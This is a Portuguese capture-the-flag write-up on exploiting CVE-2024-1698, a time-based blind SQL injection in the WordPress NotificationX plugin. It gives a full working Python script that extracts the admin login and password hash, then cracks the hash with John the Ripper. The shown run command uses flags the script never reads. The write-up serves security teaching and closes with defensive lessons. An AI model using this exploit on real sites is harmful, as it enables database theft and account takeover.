# Writeup da Semana #8 - CTF (SQL Injection)

## Introdução

Este desafio centra-se na exploração de **vulnerabilidades de SQL Injection** num site WordPress. O objetivo principal foi identificar falhas num endpoint da API, aproveitando uma vulnerabilidade existente para extrair informações sensíveis da base de dados, incluindo a palavra-passe do administrador (armazenada como hash) e revertê-la para encontrar a flag. 

Este desafio baseia-se em conceitos amplamente discutidos na área da segurança web, destacando a importância de práticas como validação de entradas, atualizações regulares de software e uso de algoritmos robustos para armazenamento de palavras-passe.

---

## Análise do Desafio

### 1. Recolha de Informações

O primeiro passo foi realizar um reconhecimento inicial do site WordPress vulnerável, alojado no endereço `http://44.242.216.18:5008/`. Para tal, utilizámos ferramentas como `wpscan` e `whatweb`, que permitiram identificar informações relevantes sobre as versões do WordPress e dos plugins instalados.

#### Resultados:
- **WordPress:** Identificámos a versão do WordPress e os plugins instalados.
- **Plugin vulnerável:** Foi identificado o plugin **NotificationX**, amplamente utilizado para notificações e análises.

#### Vulnerabilidade associada:
Após uma pesquisa em bases de dados públicas, encontrámos uma falha conhecida no plugin NotificationX documentada sob o **CVE-2024-1698**. Trata-se de uma vulnerabilidade de **Blind SQL Injection não autenticada**, localizada no endpoint da API `/wp-json/notificationx/v1/analytics`.

---

### 2. Exploração da Vulnerabilidade

A vulnerabilidade permitiu a execução de consultas SQL arbitrárias, possibilitando a extração de dados da base de dados do WordPress. Esta exploração foi realizada utilizando um script Python personalizado.

#### Classificação da vulnerabilidade:
- **Tipo:** Blind SQL Injection (baseada em tempo)
- **Endpoint vulnerável:** `/wp-json/notificationx/v1/analytics`
- **CVE:** CVE-2024-1698

#### Estratégia de ataque:
O objetivo foi executar consultas SQL maliciosas para:
1. Obter o nome de utilizador do administrador (user_login).
2. Obter o hash da palavra-passe associada (user_pass).

#### Script Python:

```python
import requests
import string
from sys import exit

delay = 0.3  # Tempo de espera para diferenciar respostas
url = "http://44.242.216.18:5008/wp-json/notificationx/v1/analytics"

admin_username = ""
admin_password_hash = ""
session = requests.Session()

# Determinar o comprimento do nome de utilizador do administrador
username_length = 0
for length in range(1, 41):
    resp_length = session.post(url, data={
        "nx_id": 1337,
        "type": f"clicks`=IF(LENGTH((select user_login from wp_users where id=1))={length},SLEEP({delay}),null)-- -"
    })
    if resp_length.elapsed.total_seconds() > delay:
        username_length = length
        print("Comprimento do nome de utilizador do administrador:", username_length)
        break

# Descobrir o nome de utilizador caractere a caractere
for idx_username in range(1, username_length + 1):
    for ascii_val_username in map(chr, range(32, 127)):
        resp_username = session.post(url, data={
            "nx_id": 1337,
            "type": f"clicks`=IF(ASCII(SUBSTRING((select user_login from wp_users where id=1),{idx_username},1))={ord(ascii_val_username)},SLEEP({delay}),null)-- -"
        })
        if resp_username.elapsed.total_seconds() > delay:
            admin_username += ascii_val_username
            print("Nome de utilizador do administrador:", admin_username)
            break

# Descobrir o hash da palavra-passe caractere a caractere
for idx_password in range(1, 41):
    for ascii_val_password in map(chr, range(32, 127)):
        resp_password = session.post(url, data={
            "nx_id": 1337,
            "type": f"clicks`=IF(ASCII(SUBSTRING((select user_pass from wp_users where id=1),{idx_password},1))={ord(ascii_val_password)},SLEEP({delay}),null)-- -"
        })
        if resp_password.elapsed.total_seconds() > delay:
            admin_password_hash += ascii_val_password
            print("Hash da palavra-passe do administrador:", admin_password_hash)
            break
```

#### Execução do Script:

Executámos o script com o seguinte comando:
```bash
python3 exploit.py --url http://44.242.216.18:5008/ --debug --sleep-time 0.5
```

#### Resultados:
Após a execução, obtivemos os seguintes dados:
- Nome de utilizador do administrador: `admin`
- Hash da palavra-passe: `$P$BuRuB0Mi3926H8h.hcA3pSrUPyq0o10`

---

### 3. Política de Armazenamento de Palavras-Passe

No WordPress, as palavras-passe são armazenadas como hashes utilizando o algoritmo **PHPass**. Este método emprega **salt** e múltiplas iterações de hashing, aumentando a resistência a ataques de força bruta e tabelas de arco-íris.

#### Segurança do método:
Embora o PHPass seja robusto, a segurança depende da complexidade da palavra-passe original. Palavras-passe fracas continuam vulneráveis a ataques de dicionário e força bruta.

---

### 4. Reversão do Hash

Para reverter o hash e obter a palavra-passe original, utilizámos a ferramenta **John the Ripper** com a wordlist `rockyou.txt`.

#### Comando utilizado:
```bash
john --format=phpass --wordlist=rockyou.txt hash.txt
```

#### Resultado:
Após a execução, a palavra-passe foi identificada como:
- **Palavra-passe do administrador:** `heartbroken`

---

### 5. Flag

A flag do desafio foi formatada como indicado:
```
flag{heartbroken}
```

---

## Conclusões

Este desafio ilustra a gravidade das vulnerabilidades presentes em sistemas web desatualizados e mal configurados. Os principais pontos a salientar são:

1. **Atualizações regulares:** Garantir que o software e os plugins estejam atualizados é essencial para prevenir explorações de vulnerabilidades conhecidas.
2. **Validação de entradas:** Implementar validações rigorosas e consultas SQL parametrizadas pode mitigar ataques de SQL Injection.
3. **Políticas de segurança:** Promover o uso de palavras-passe fortes e únicas, associadas a algoritmos de hashing modernos, reduz significativamente o risco de ataques.

Além disso, este exercício reforça a importância de realizar auditorias regulares de segurança e de usar ferramentas automáticas para detetar vulnerabilidades em tempo útil. Finalmente, demonstrou-se que mesmo com medidas de proteção, como hashing, a segurança final depende da qualidade das palavras-passe e das configurações gerais do sistema.
